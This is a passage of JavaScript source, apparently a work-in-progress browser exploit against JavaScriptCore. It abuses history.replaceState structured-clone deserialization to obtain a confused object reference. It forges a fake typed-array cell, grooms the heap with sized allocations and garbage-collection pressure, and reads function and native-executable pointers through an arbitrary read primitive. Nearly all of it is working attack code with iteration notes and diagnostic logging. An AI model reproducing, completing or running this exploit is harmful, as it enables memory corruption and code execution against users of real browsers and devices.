  // reification copies the values into a butterfly and clears the inline
  // slots. The fake cell lives in exactly those inline slots, so its
  // m_vector and m_length read back as 0 -- every index is out of bounds,
  // candidate[i] is undefined, and that is the 0x30 zero bytes
  // (`zero-header-miss`). Not a GC lottery: it happens on every attempt.
  //
  // Four plain properties, no deletes, stay in fast-mode inline storage, and
  // JSC's GC does not move objects, so the record holds still:
  //   +0x00 q0  JSCell header (structureID 0x4250, type 0x28, flags 0x06)
  //   +0x08 q1  butterfly word -- unused by typed arrays
  //   +0x10 q2  m_vector = rwView's cell, so the first read returns the
  //             genuine Uint8Array header and supplies the real structureID
  //   +0x18 q3  m_length -- a pointer-sized value, always >= CELL_BYTES
  fakeHost = {
    q0: encodedHeaderNumber(),
    q1: 1.1,
    q2: rwView,
    q3: lengthWord,
  };

  if (
    !Number.isFinite(fakeHost.q0) ||
    fakeHost.q2 !== rwView ||
    fakeHost.q3 !== lengthWord ||
    rwView[0] !== 0x3c ||
    targetView[0] !== 0xa5 ||
    typeof nativeTarget !== "function"
  )
    throw new Error("fake-host-shape-failed");

  anchorElement = document.createElement("textarea");
  markerObjectA = { marker: 0x4d41524b, kind: "probe-marker-a" };
  markerObjectB = { marker: 0x4d41524c, kind: "probe-marker-b" };
  holderGuardA = { marker: 0x484f4c44 };
  holderGuardB = { marker: 0x47554152 };
  targetHolder = {
    q0: nativeTarget,
    q1: anchorElement,
    q2: markerObjectA,
    q3: markerObjectB,
    q4: holderGuardA,
    q5: holderGuardB,
  };

  if (
    targetHolder.q0 !== nativeTarget ||
    targetHolder.q1 !== anchorElement ||
    targetHolder.q2 !== markerObjectA ||
    targetHolder.q3 !== markerObjectB ||
    targetHolder.q4 !== holderGuardA ||
    targetHolder.q5 !== holderGuardB ||
    anchorElement === null ||
    typeof anchorElement !== "object" ||
    markerObjectA.marker !== 0x4d41524b ||
    markerObjectB.marker !== 0x4d41524c
  )
    throw new Error("probe-holder-shape-failed");
}

function buildAndStoreGraph() {
  referenceTarget = { marker: 0x51515151, kind: "serialized-reference" };

  emit("SSV-BUILD", `k=${K}-n=${DRAIN_COUNT}` +
    `-profile=${HX_MEM ? HX_MEM.name : "none"}` +
    `-drainSz=${hex(DRAIN_SIZE)}` +
    `-fl=0x${FILLER_LEN.toString(16)}-ci=0x${CONTROL_INDEX.toString(16)}`);
  fillerGraph = new Array(FILLER_LEN);
  let pos = 0;
  // run48: the BigInt is load-bearing on 14.04. Without it the clone comes
  // back clean (len=65536, duplicate still shared) and the SSV never fires;
  // with it the state returns len=327681 with the duplicate broken. The
  // reference file's "clone throws on BigInt" note is wrong for this build.
  const huge = 1n << 40n;
  for (let b = 0; b < fillerBigints() && pos < FILLER_LEN; ++b)
    fillerGraph[pos++] = huge + BigInt(b);
  while (pos < FILLER_LEN) fillerGraph[pos++] = {};

  // run55: the alias lands on the last object, so the last object is the lever.
  // "tag" makes it an object we can recognise by its property, "dbl" leaves a
  // placeholder that storeLastDouble() replaces once fakeAddress is known.
  if (lastSlotMode === "tag" && FILLER_LEN > 0) {
    lastProbe = { probe: 0x51 + (lastTagValue & 0xf) };
    fillerGraph[FILLER_LEN - 1] = lastProbe;
  } else if (FILLER_LEN > 0) {
    lastProbe = fillerGraph[FILLER_LEN - 1];
  }

  outerGraph = new Array(CONTROL_INDEX + 1);
  outerGraph[0] = fillerGraph;
  outerGraph[1] = referenceTarget;
  outerGraph[2] = referenceTarget;
  outerGraph[CONTROL_INDEX] = CONTROL_INT;
  emit("SSV-BUILT", `duplicate-index=${DUPLICATE_INDEX}`);

  emit("SSV-STORE-ENTER", `writer-ref=0x${(0x10000 - K).toString(16)}`);
  history.replaceState(outerGraph, "");
  emit("SSV-STORED", "fake-host-and-probe-holder-not-serialized");
}

// run48: the v37 build kept one BigInt in the filler graph and the clone came
// back with length 0x50001; the v38 port replaced it with a plain object and
// the length check stopped passing. Measure both round-trips once so the next
// run tells us which filler produces the corrupted length.
let serializeProbed = false;

function probeSerializedLength(withBigInt) {
  let root = null;
  try {
    const filler = new Array(FILLER_LEN);
    for (let i = 0; i < FILLER_LEN; ++i)
      filler[i] = withBigInt && i === 0 ? 1n << 40n : {};
    const fence = { marker: 0x51515151, kind: "probe" };
    root = new Array(CONTROL_INDEX + 1);
    root[0] = filler;
    root[1] = fence;
    root[2] = fence;
    root[CONTROL_INDEX] = CONTROL_INT;
    history.replaceState(root, "");
    const st = history.state;
    const len = st && typeof st.length === "number" ? st.length : -1;
    const dupEq = st ? st[1] === st[2] : "?";
    return (
      `len=${len}-dup-eq=${dupEq}-type=${typeof st}` +
      `-array=${Array.isArray(st)}`
    );
  } catch (e) {
    return `throw=${(e && e.name) || "Error"}`;
  } finally {
    try {
      history.replaceState(null, "");
    } catch (e) {}
    root = null;
  }
}

function probeSerializationOnce() {
  if (serializeProbed) return;
  serializeProbed = true;
  emit(
    "SERIALIZE-PROBE",
    `plain=${probeSerializedLength(false)}` +
      `-bigint=${probeSerializedLength(true)}`,
  );
}

function prepareAddrof() {
  capturedWords = new Uint16Array(16);
  getterCarrier = function getterCarrierFunction() {
    return 7;
  };

  emit("ADDROF-PREP-BEGIN", `slots=${CARRIER_SLOTS}-bytes=${CARRIER_BYTES}`);
  // Allocate the bulk first, then build fakeHost: that puts the carrier
  // butterfly ahead of the delicate object rather than behind it.
  for (let i = 0; i < CARRIER_SLOTS; i++) getterCarrier[i] = 0;
  buildFakeHost();
  for (let i = 0; i < 8; ++i) rwView[IDENT_OFFSET + i] = identityMagic[i];
  getterCarrier[0] = fakeHost;
  getterCarrier[1] = targetHolder;
  getterCarrier[2] = fakeHost;
  getterCarrier[3] = targetHolder;

  preparedSymbolObject = prepareSymbolWrapper(getterCarrier);
  emit("ADDROF-WRAPPER-READY", `wait=${CAPTURE_DELAY_MS}ms`);

  setTimeout(runAddrofCapture, CAPTURE_DELAY_MS);
  setTimeout(beginComposition, COMPOSE_DELAY_MS);
}

function runAddrofCapture() {
  try {
    capturedString = symbolToString.call(preparedSymbolObject);
    copiedLength = capturedString.length;
    for (let i = 0; i < 16; i++)
      capturedWords[i] = capturedString.charCodeAt(7 + i);

    capturedString = null;

    captureState = 1;
  } catch (error) {
    captureError = error;
    captureState = -1;
  }
}

// run45: Array predecessor in JSValue Gigacage.
// Fill with fakeAddress encoded as float64 for adjacency with finalHole butterfly.
function buildPredecessorString(pointer) {
  const ph = Math.floor(pointer / 0x100000000);
  const pl = pointer - ph * 0x100000000;
  if (
    !plausibleCell(pointer) ||
    ph < 0 || ph > 0xffff ||
    Math.floor(pl) !== pl ||
    pl < 0 || pl > 0xffffffff ||
    pl + ph * 0x100000000 !== pointer
  )
    throw new Error("invalid-low48-fake-address");
  pointerLow = pl;
  pointerHigh = ph;
  scratchWords[0] = pl;
  scratchWords[1] = ph;
  const fakeF64 = scratchDouble[0];
  const slots = Math.max(1, (PREDECESSOR_SIZE >> 3) - 1);
  const pred = new Array(slots);
  for (let i = 0; i < slots; i++) pred[i] = fakeF64;
  predecessorStr = pred;
  predecessorWords = { length: slots * 2 };
  return predecessorStr;
}

function clearPredecessor() {
  // run45: Array predecessor; zero length before null so butterfly returns to cage.
  if (predecessorStr !== null && predecessorStr.length) predecessorStr.length = 0;
  predecessorStr = null;
  predecessorWords = null;
}

// run53: describe history.state before drawing conclusions about the slot.
// Every read here is guarded and every probe is a plain property access, so a
// scribbled state reports itself instead of throwing out of the composition.
function describeState(state, candidate) {
  let isArray = "?";
  let len = "?";
  try { isArray = Array.isArray(state); len = state.length; } catch (error) {
    emit("SSV-STATE-FAIL", String(error?.name).slice(0, 24));
    return;
  }

  let filler = "?";
  let fillerIsArray = "?";
  let fillerLen = "?";
  let control = "?";
  try {
    const f = state[0];
    fillerIsArray = Array.isArray(f);
    filler = typeof f;
    fillerLen = f && typeof f.length === "number" ? f.length : "?";
  } catch (_) {}
  try { control = state[CONTROL_INDEX] === CONTROL_INT; } catch (_) {}

  emit(
    "SSV-STATE",
    `fl=0x${FILLER_LEN.toString(16)}-ci=0x${CONTROL_INDEX.toString(16)}` +
      `-isarr=${isArray}-len=${len}-r0=${filler}` +
      `-r0arr=${fillerIsArray}-r0len=${fillerLen}` +
      `-ctrl=${control}`,
  );

  // Is the candidate one of the graph's own values? A hit gives its index,
  // which says whether the deserializer substituted a filler element (index
  // inside filler) or reused a root slot.
  let rootHit = -1;
  let fillerHit = -1;
  try {
    const n = Math.min(typeof len === "number" ? len : 0, CONTROL_INDEX + 1);
    for (let i = 0; i < n; ++i) {
      if (i !== DUPLICATE_INDEX && state[i] === candidate) { rootHit = i; break; }
    }
  } catch (_) {}
  try {
    const f = state[0];
    if (Array.isArray(f)) {
      const n = Math.min(f.length, 0x20000);
      for (let i = 0; i < n; ++i) {
        if (f[i] === candidate) { fillerHit = i; break; }
      }
    }
  } catch (_) {}

  emit(
    "SSV-STATE-FIND",
    `root=${rootHit}-filler=${fillerHit}` +
      `-same=${candidate === lastProbe}` +
      `-dup=${candidate === state[1]}` +
      `-r0last=${SHORT(state[0] && state[0][FILLER_LEN - 1])}` +
      `-r1=${SHORT(state[1])}-r2=${SHORT(state[DUPLICATE_INDEX])}`,
  );

  // Does the array claim more slots than the vector can hold? If reads past
  // the real capacity still return values instead of undefined, the length is
  // not the only corrupted field and the array is an out-of-bounds window.
  emit(
    "SSV-STATE-OOB",
    `at_fffe=${SHORT(state[0xfffe])}-at_ffff=${SHORT(state[0xffff])}` +
      `-at_10000=${SHORT(state[0x10000])}-at_10001=${SHORT(state[0x10001])}` +
      `-at_20000=${SHORT(state[0x20000])}`,
  );
}

function SHORT(value) {
  if (value === null) return "null";
  const t = typeof value;
  if (t === "number") return "n:" + (Number.isFinite(value) ? Math.trunc(value) : t);
  if (t === "object") return value === undefined ? "undef" : "obj";
  if (t === "string") return "s" + value.length;
  return t;
}

// run55: rebuild the graph with the last filler slot holding a double whose
// bits are `pointer`. If the deserializer reinterprets that slot's raw bits as
// a JSValue, the confused slot becomes an object at that address -- the fake
// cell we already prepared at host+0x10 -- and the primitive is done.
function storeLastDouble(pointer) {
  try {
    // JSC stores a double in a JSValue slot *encoded*: raw bits = d + 2^49.
    //   "dbl"    stores bits(fakeAddress)      -> raw slot = fakeAddress + 2^49
    //   "dblenc" stores bits(fakeAddress - 2^49) -> raw slot = fakeAddress
    //
    // "tail" goes further: the last `tailCount` slots become numbers, which the
    // reference table skips, so the table ends `tailCount` entries before the
    // index the deserializer will use. That is the out-of-bounds read.
    const encoded = lastSlotMode === "dblenc";
    const target = encoded
      ? BigInt.asUintN(64, BigInt(pointer) - (1n << 49n))
      : BigInt(pointer);
    scratchWords[0] = Number(target & 0xffffffffn);
    scratchWords[1] = Number((target >> 32n) & 0xffffffffn);
    const bits = scratchDouble[0];

    const filler = new Array(FILLER_LEN);
    let pos = 0;
    const huge = 1n << 40n;
    for (let b = 0; b < fillerBigints() && pos < FILLER_LEN; ++b)
      filler[pos++] = huge + BigInt(b);
    const tail =
      lastSlotMode === "tail" ? Math.min(tailCount, FILLER_LEN - pos) : 1;
    while (pos < FILLER_LEN - tail) filler[pos++] = {};
    // The tail is numbers. In "dbl"/"dblenc" the single number carries the
    // fake address; in "tail" it only has to not be an object.
    for (let t = 0; t < tail; ++t) {
      filler[pos++] = lastSlotMode === "tail" ? 0 : bits;
    }

    const root = new Array(CONTROL_INDEX + 1);
    root[0] = filler;
    root[1] = referenceTarget;
    root[2] = referenceTarget;
    root[CONTROL_INDEX] = CONTROL_INT;

    history.replaceState(root, "");
    fillerGraph = filler;
    outerGraph = root;
    lastProbe =
      tail > 0 && lastSlotMode === "tail"
        ? filler[FILLER_LEN - tail - 1]
        : filler[FILLER_LEN - 1];
    emit(
      "SSV-STORE-LASTDBL",
      `at=${FILLER_LEN - 1}-bits=${hex(pointer)}-mode=${lastSlotMode}` +
        `-tail=${tail}-objs=${FILLER_LEN - tail}` +
        `-finite=${Number.isFinite(bits)}`,
    );
  } catch (error) {
    emit("SSV-STORE-LASTDBL-FAIL", String(error?.name).slice(0, 24));
  }
}

function loadHistoryCritical() {
  let result = null;
  let candidate = null;
  let rwHeaderCaptured = false;
  let rwVectorTouched = false;
  try {
    result = history.state;
    compositionLength = result.length;

    if (compositionLength !== EXPECTED_LENGTH) {
      // run48: the state length is a strong signal but not the only one --
      // the duplicate-reference check below is what actually proves the
      // clone graph came back. Log the real number instead of aborting.
      emit(
        "COMPOSITION-LENGTH-NOTE",
        `len=${compositionLength}-expected=${EXPECTED_LENGTH}` +
          `-dup-eq=${result[1] === result[DUPLICATE_INDEX]}` +
          `-type=${typeof result[DUPLICATE_INDEX]}-continuing=true`,
      );
    }

    if (
      typeof result[DUPLICATE_INDEX] !== "object" ||
      result[DUPLICATE_INDEX] === null
    ) {
      // run55: a number here is the answer to the last-double experiment: the
      // value was copied faithfully, so the slot is read as a value and not as
      // raw bits. An object where a number was stored is the opposite.
      try {
        emit(
          "SSV-SLOT-TYPE",
          `type=${typeof result[DUPLICATE_INDEX]}` +
            `-value=${typeof result[DUPLICATE_INDEX] === "number"
              ? result[DUPLICATE_INDEX]
              : "n/a"}` +
            `-last=${lastSlotMode}-fl=0x${FILLER_LEN.toString(16)}`,
        );
      } catch (_) {}
      result[DUPLICATE_INDEX] = undefined;
      result = null;
      clearPredecessor();
      retrySafe = true;
      compositionState = 2;
      return;
    }

    if (result[1] === result[DUPLICATE_INDEX]) {
      result[DUPLICATE_INDEX] = undefined;
      candidate = null;
      result = null;
      clearPredecessor();
      retrySafe = true;
      compositionState = 2;
      return;
    }

    candidate = result[DUPLICATE_INDEX];
    candidateEverReturned = true;

    // run53: the state itself has to be described before anything is concluded
    // about the slot. Three facts decide where the corruption lives:
    //   - is the outer array still an array, and what is its length
    //   - is the filler array still at [0], and is the control int still at
    //     [CONTROL_INDEX]
    //   - can the candidate be found among the graph's own slots (and where)
    // If the graph is coherent except for the length word, the confusion is
    // in the array header. If the candidate is a filler element, the index
    // arithmetic substituted it. If neither, the state is scribbled.
    describeState(result, candidate);

    result[DUPLICATE_INDEX] = undefined;
    result = null;

    if (uint8StructureID === 0) {
      const found = findUint8Structure(candidate);
      // run51: a miss must NOT return early -- falling through to the header
      // read is what names the candidate (ZERO-HEADER-DIAG/-ID). If the scan
      // simply could not steer the object, the diag lines are the evidence.
      if (found !== 0) uint8StructureID = found;
    }
    const headerSID = uint8StructureID === 0 ? 0x4250 : uint8StructureID;
    fakeHost.q0 = headerNumber(headerSID, 0, 0x28, 0x06, 0x01);

    readBytes(rwHeader, candidate, CELL_BYTES);
    rwHeaderCaptured = true;

    const rwSID = uint32At(rwHeader, 0);
    const rwButterfly = low48At(rwHeader, 8);
    const rwLength = uint32At(rwHeader, 0x18);
    rwOriginalVector = low48At(rwHeader, 0x10);

    const rwTailByte = rwHeader[0x20];
    const rwOffsetZero =
      allZero(rwHeader, 0x21, 0x28) && (rwTailByte === 0 || rwTailByte === 2);

    profile.carrierSID = rwSID;
    profile.carrierType = rwHeader[5];
    profile.carrierFlags = rwHeader[6];
    profile.carrierMode = rwHeader[0x1c];
    profile.carrierByte28 = rwHeader[0x28];
    profile.carrierByte20 = rwHeader[0x20];

    rwHeaderOK =
      rwSID >= 0x100 &&
      rwSID < 0x08000000 &&
      rwHeader[4] === 0 &&
      (rwHeader[7] === 0 || rwHeader[7] === 1) &&
      rwHeader[0x0e] === 0 &&
      rwHeader[0x0f] === 0 &&
      rwButterfly > 0x100000000 &&
      rwButterfly % 8 === 0 &&
      rwHeader[0x16] === 0 &&
      rwHeader[0x17] === 0 &&
      rwOriginalVector > 0x100000000 &&
      rwOriginalVector % 8 === 0 &&
      rwLength === RW_BUFFER_SIZE &&
      rwHeader[0x1d] === 0 &&
      rwHeader[0x1e] === 0 &&
      rwHeader[0x1f] === 0 &&
      rwOffsetZero;

    if (!rwHeaderOK) {
      zeroHeaderMiss = allZero(rwHeader, 0, CELL_BYTES);
      // run49: "every index lies out of bounds" (zeros) has two very
      // different causes and they need opposite fixes: either the clone
      // handed back a fake typed array whose vector/length read 0, or it
      // handed back an ordinary object with no indexed properties at all.
      try {
        emit(
          "ZERO-HEADER-DIAG",
          `cand=${typeof candidate}` +
            `-len=${candidate.length}` +
            `-bl=${candidate.byteLength}` +
            `-isarr=${Array.isArray(candidate)}` +
            `-eq-host=${candidate === fakeHost}` +
            `-eq-view=${candidate === rwView}` +
            `-eq-target=${candidate === targetHolder}` +
            `-v0=${typeof candidate[0]}` +
            `-bpe=${candidate.BYTES_PER_ELEMENT}` +
            `-tag=${({}).toString.call(candidate)}`,
        );
        emit(
          "ZERO-HEADER-ID",
          `id=${candidateIdentityLine(candidate)}` +
            `-slot=${candidateSlotLine(candidate)}` +
            `-shape=${candidateShapeLine(candidate)}` +
            `-host=${fakeHost === null ? "null" : "ok"}` +
            `-host-q2=${fakeHost !== null && fakeHost.q2 === rwView}` +
            `-host-q3=${fakeHost !== null && fakeHost.q3 === lengthWord}`,
        );
        emit("ZERO-HEADER-KIND", candidateKindLine(candidate));
        emit("ZERO-HEADER-HEX", `hex=${dumpHex(rwHeader, CELL_BYTES)}`);
      } catch (diagError) {
        emit("ZERO-HEADER-DIAG-FAIL", `${diagError?.name}`);
      }
      retrySafe =
        zeroHeaderMiss && !rwVectorTouched && !candidateMutationStarted;
      candidate = null;
      clearPredecessor();
      compositionState = 3;
      return;
    }

    rwVectorTouched = true;
    const identityProved = runIdentityProof(candidate);
    rwVectorTouched = false;
    if (!identityProved) {
      candidate = null;
      clearPredecessor();
      compositionState = 3;
      return;
    }

    for (let i = 0; i < 8; ++i) scratchBytes[i] = rwHeader[i];
    if (scratchBytes[6] >= 2) {
      scratchBytes[6] -= 2;
    } else {
      scratchBytes[6] = (scratchBytes[6] + 0x100 - 2) & 0xff;
      scratchBytes[7] = (scratchBytes[7] - 1) & 0xff;
    }
    const upgradedHeader = scratchDouble[0];

    const upgradedFinite =
      upgradedHeader === upgradedHeader &&
      upgradedHeader !== Infinity &&
      upgradedHeader !== -Infinity;
    if (!upgradedFinite) {
      candidate = null;
      clearPredecessor();
      compositionState = 3;
      return;
    }

    candidateMutationStarted = true;
    fakeHost.q0 = upgradedHeader;
    if (fakeHost.q0 !== upgradedHeader) {
      candidate = null;
      clearPredecessor();
      compositionState = 3;
      return;
    }

    rwVectorTouched = true;
    aimCarrier(candidate, targetAddress);

    const holderRepeated = readTwiceMatches(holderHeader, rwView, HOLDER_BYTES);
    const holderSID = uint32At(holderHeader, 0);
    const holderButterflyZero = allZero(holderHeader, 0x08, 0x10);

    nativeTargetAddress = low48At(holderHeader, 0x10);
    anchorElementAddress = low48At(holderHeader, 0x18);
    markerAAddress = low48At(holderHeader, 0x20);
    markerBAddress = low48At(holderHeader, 0x28);
    const holderGuardAAddress = low48At(holderHeader, 0x30);
    const holderGuardBAddress = low48At(holderHeader, 0x38);
    profile.holderSID = holderSID;
    profile.holderType = holderHeader[5];
    profile.holderFlags = holderHeader[6];

    holderHeaderOK =
      holderRepeated &&
      holderSID >= 0x100 &&
      holderSID < 0x08000000 &&
      targetAddress % 0x10 === 0 &&
      holderHeader[4] === 0 &&
      (holderHeader[7] === 0 || holderHeader[7] === 1) &&
      holderButterflyZero &&
      plausibleCell(nativeTargetAddress) &&
      plausibleCell(anchorElementAddress) &&
      plausibleCell(markerAAddress) &&
      plausibleCell(markerBAddress) &&
      plausibleCell(holderGuardAAddress) &&
      plausibleCell(holderGuardBAddress) &&
      canonicalLow48(holderHeader, 0x10) &&
      canonicalLow48(holderHeader, 0x18) &&
      canonicalLow48(holderHeader, 0x20) &&
      canonicalLow48(holderHeader, 0x28) &&
      canonicalLow48(holderHeader, 0x30) &&
      canonicalLow48(holderHeader, 0x38) &&
      nativeTargetAddress !== anchorElementAddress &&
      nativeTargetAddress !== markerAAddress &&
      anchorElementAddress !== markerAAddress &&
      markerAAddress !== markerBAddress &&
      holderGuardAAddress !== holderGuardBAddress;

    if (!holderHeaderOK) {
      restoreCarrier(candidate);
      rwVectorTouched = false;
      candidate = null;
      clearPredecessor();
      compositionState = 3;
      return;
    }

    aimCarrier(candidate, nativeTargetAddress);
    readBytes(targetHeader, rwView, FUNCTION_BYTES);

    functionStructureID = uint32At(targetHeader, 0);
    const functionButterfly = low48At(targetHeader, 0x08);
    const functionScope = low48At(targetHeader, 0x10);
    executableAddress = low48At(targetHeader, 0x18);
    profile.functionSID = functionStructureID;
    profile.functionType = targetHeader[5];
    profile.functionFlags = targetHeader[6];
    const functionType1 = targetHeader[5];
    functionHeaderOK =
      functionStructureID >= 0x100 &&
      functionStructureID < 0x08000000 &&
      nativeTargetAddress % 0x10 === 0 &&
      targetHeader[4] === 0 &&
      (targetHeader[7] === 0 || targetHeader[7] === 1) &&
      targetHeader[0x0e] === 0 &&
      targetHeader[0x0f] === 0 &&
      targetHeader[0x16] === 0 &&
      targetHeader[0x17] === 0 &&
      targetHeader[0x1e] === 0 &&
      targetHeader[0x1f] === 0 &&
      functionButterfly > 0x100000000 &&
      functionButterfly <= 0xffffffffffff &&
      functionButterfly % 8 === 0 &&
      functionScope > 0x100000000 &&
      functionScope <= 0xffffffffffff &&
      functionScope % 8 === 0 &&
      executableAddress > 0x100000000 &&
      executableAddress <= 0xffffffffffff &&
      executableAddress % 0x10 === 0 &&
      (executableAddress & 1) === 0;

    if (!functionHeaderOK) {
      restoreCarrier(candidate);
      rwVectorTouched = false;
      candidate = null;
      clearPredecessor();
      compositionState = 3;
      return;
    }

    aimCarrier(candidate, executableAddress);
    readBytes(targetHeader, rwView, NATIVE_EXECUTABLE_BYTES);

    nativeExecutableStructureID = uint32At(targetHeader, 0);
    nativeFunctionAddress = low48At(targetHeader, 0x28);
    nativeConstructorAddress = low48At(targetHeader, 0x30);
    profile.nativeExecSID = nativeExecutableStructureID;
    profile.nativeExecType = targetHeader[5];
    profile.nativeExecFlags = targetHeader[6];

    const nativeExecType1 = targetHeader[5];

    nativeExecutableHeaderOK =
      nativeExecutableStructureID >= 0x100 &&
      nativeExecutableStructureID < 0x08000000 &&
      targetHeader[4] === 0 &&
      (targetHeader[7] === 0 || targetHeader[7] === 1) &&
      targetHeader[0x2e] === 0 &&
      targetHeader[0x2f] === 0 &&
      targetHeader[0x36] === 0 &&
      targetHeader[0x37] === 0 &&
      plausibleAddress(nativeFunctionAddress) &&
      plausibleAddress(nativeConstructorAddress) &&
      canonicalLow48(targetHeader, 0x28) &&
      canonicalLow48(targetHeader, 0x30) &&
      nativeFunctionAddress !== nativeConstructorAddress;

    if (!nativeExecutableHeaderOK) {
      restoreCarrier(candidate);
      rwVectorTouched = false;
      candidate = null;
      clearPredecessor();
      compositionState = 3;
      return;
    }

    aimCarrier(candidate, nativeTargetAddress);
    const executableAddress2 = low48At(rwView, 0x18);
    const functionType2 = rwView[5];

    aimCarrier(candidate, executableAddress);
    const nativeFunctionAddress2 = low48At(rwView, 0x28);
    const nativeConstructorAddress2 = low48At(rwView, 0x30);
    const nativeExecutableType2 = rwView[5];

    pointersRepeated =
      executableAddress2 === executableAddress &&
      nativeFunctionAddress2 === nativeFunctionAddress &&
      nativeConstructorAddress2 === nativeConstructorAddress &&
      functionType2 === functionType1 &&
      nativeExecutableType2 === nativeExecType1;

    restoreCarrier(candidate);
    rwVectorTouched = false;
    targetView[0] = 0xa5;
    rwMirror[0] = 0x3c;
    restoreObserved =
      rwView[0] === 0x3c && rwMirror[0] === 0x3c && targetView[0] === 0xa5;

    liveCandidate = candidate;
    candidate = null;
    clearPredecessor();
    compositionState = 1;
  } catch (error) {
    retrySafe =
      candidate === null &&
      result === null &&
      !rwHeaderCaptured &&
      error?.name === "TypeError";
    if (result !== null) {
      try {
        result[DUPLICATE_INDEX] = undefined;
      } catch {}
    }
    if (candidate !== null && rwHeaderCaptured && rwVectorTouched) {
      try {
        restoreCarrier(candidate);
      } catch {}
    }
    candidate = null;
    result = null;
    try {
      targetView[0] = 0xa5;
    } catch {}
    try {
      rwMirror[0] = 0x3c;
    } catch {}
    try {
      clearPredecessor();
    } catch {}
    compositionError = error;
    compositionState = -1;
  }
}

// run59: drains are the bulk filler that pushes the JavaScriptCore heap into a
// collection; they have to stay alive for the whole page, so they live in their
// own bank rather than in keepAlive (which is dropped on every retry).
let drainBank = null;

function ensureDrainBank() {
  if (drainBank !== null) return;
  drainBank = new Array(DRAIN_COUNT);
  for (let i = 0; i < DRAIN_COUNT; ++i) drainBank[i] = buffer(DRAIN_SIZE);
  emit(
    "DRAIN-BANK",
    `n=${DRAIN_COUNT}-bytes=${DRAIN_COUNT * DRAIN_SIZE}` +
      `-total=${((DRAIN_COUNT * DRAIN_SIZE) / 1048576).toFixed(1)}MB`,
  );
}

function runGroomAndLoad() {
  try {
    emit("SSV-GROOM-ENTER", `n=${DRAIN_COUNT}`);

    // run45: Array butterfly holes in JSValue Gigacage.
    // String holes (fastMalloc, run42-44) proved wrong pool — arrlen always 65536.
    // Clone outer-array butterfly lives in JSValue Gigacage; Array holes match.
    // Freed by zeroing .length first so butterfly returns to cage before GC.
    // Kick arrays (doubles) also in JSValue Gigacage — same pool fills → forces GC.

    // run59: the drain bank is built once per page, not once per attempt.
    // With the dev preset (n=512) that is 8 MB; rebuilding it every attempt is
    // what made the renderer die around attempt 3 with no give-up line. The
    // bank is kept alive for the page, which is what the old code did anyway
    // (it pushed every buffer into keepAlive), only without the churn.
    ensureDrainBank();

    // Allocate holes in sequential order: they pack contiguously in bmalloc.
    const holes = [
      buffer(BUTTERFLY_HOLE_SIZE), // [0] bfly1
      buffer(SEPARATOR_SIZE),       // [1] sep2  — kept alive (blocks coalescing)
      buffer(BUTTERFLY_HOLE_SIZE), // [2] bfly2
      buffer(SEPARATOR_SIZE),       // [3] sep   — kept alive
      buffer(EARLY_HOLE_SIZE),     // [4] earlyHole
      buffer(GUARD_SIZE),          // [5] guard  — kept alive
    ];
    // Predecessor: Array in JSValue Gigacage, contiguous with finalHole.
    // buildPredecessorString fills Array with the confused slot's target
    // encoded as float64.
    //
    // run51: on the first attempt fill it with targetHolder's *real* address
    // instead. Catching the clone's duplicate slot pointing at that object
    // proves that the predecessor butterfly really does feed the clone; when
    // it does not, the zero header has nothing to do with structure IDs and
    // everything to do with placement.
    const probeTarget = attemptNumber === 1;
    const predecessorFill = probeTarget ? targetAddress : fakeAddress;
    const predecessor = buildPredecessorString(predecessorFill);
    holes.push(buffer(FINAL_HOLE_SIZE)); // [6] finalHole — freed, tracking buf lands here

    keepAlive[keepIndex++] = holes[1]; // separator2
    keepAlive[keepIndex++] = holes[3]; // separator
    keepAlive[keepIndex++] = holes[5]; // guard
    keepAlive[keepIndex++] = predecessorStr; // predecessor (kept alive)
    emit(
      "PREDECESSOR-FILLED",
      `qwords=${PREDECESSOR_SIZE / 8}` +
        `-fill=${hex(predecessorFill)}` +
        `-probe=${probeTarget ? "target" : "fake"}`,
    );

    criticalBarrier(fakeAddress, targetAddress);

    const channel2 = new MessageChannel();
    channel2.port2.onmessage = function () {
      // run47: zero freed holes' .length, then GC-pressure + tick before clone.
      // Seps/guard (indices 1,3,5) stay alive via keepAlive.
      try {
        if (holes[0]) holes[0].length = 0;
        if (holes[2]) holes[2].length = 0;
        if (holes[4]) holes[4].length = 0;
        if (holes[6]) holes[6].length = 0;
        holes.length = 0;
      } catch (_) {}
      outerGraph = null;
      fillerGraph = null;
      // run47: .length=0 does NOT synchronously release butterfly to allocator (run46 proved).
      // GC is required. Pressure via plain {} objects → JSCell pool, NOT JSValue Gigacage.
      // This triggers a JSC GC cycle that also collects the freed hole JSArrays,
      // freeing their butterflies to the bmalloc large-object freelist.
      // setTimeout(0) gives GC one event-loop tick to complete before the clone.
      try {
        const _press = new Array(200000);
        for (let _pi = 0; _pi < 200000; _pi++) _press[_pi] = {};
        _press.length = 0;
      } catch (_) {}
      setTimeout(function () {
        try {
          loadHistoryCritical();
          try { history.replaceState(null, ""); } catch (_) {}
        } catch (error) {
          try { clearPredecessor(); } catch {}
          retrySafe = true;
          compositionError = error;
          compositionState = -1;
        }
        reportComposition();
      }, 0);
    };
    channel2.port1.postMessage(0); // no transferables — just trigger async delivery
    channel2.port1.close();
    keepAlive[keepIndex++] = channel2;
    return; // reportComposition() deferred to onmessage
  } catch (error) {
    try {
      clearPredecessor();
    } catch {}
    retrySafe = true;
    compositionError = error;
    compositionState = -1;
  }
  reportComposition();
}

let barrierNode = null;

function ensureBarrierNode() {
  if (barrierNode !== null) return;
  try {
    barrierNode = document.createElement("div");
    barrierNode.style.cssText = "position:absolute;left:-9999px;top:0";
    document.body.appendChild(barrierNode);
  } catch {
    barrierNode = null;
  }
}

function defaultCriticalBarrier(fake, target) {
  try {
    const line = `CRITICAL-LOAD-NEXT-fake=${hex(fake)}-target=${hex(target)}`;
    if (barrierNode !== null) {
      barrierNode.textContent = line;
      void barrierNode.offsetWidth;
    }
    void new Blob([line], { type: "text/plain" });

    try {
      sessionStorage.setItem(burstKey, line);
    } catch {}
  } catch {}
}

function beginComposition() {
  if (captureState === 0) {
    finishEarlySafeAttempt(
      "ADDROF-NO-RESULT",
      "capture-task-did-not-finish",
      "addrof-no-result",
    );
    return;
  }
  if (captureState < 0) {
    finishEarlySafeAttempt(
      "ADDROF-THREW",
      `${captureError?.name}:` + String(captureError?.message).slice(0, 80),
      "addrof-threw",
    );
    return;
  }

  const a0 = pointerFromWords(capturedWords, 0);
  const b0 = pointerFromWords(capturedWords, 4);
  const a1 = pointerFromWords(capturedWords, 8);
  const b1 = pointerFromWords(capturedWords, 12);
  const repeated = a0 === a1 && b0 === b1;
  const distinct = a0 !== b0;
  const plausible =
    plausibleCell(a0) &&
    plausibleCell(b0) &&
    plausibleCell(a1) &&
    plausibleCell(b1);
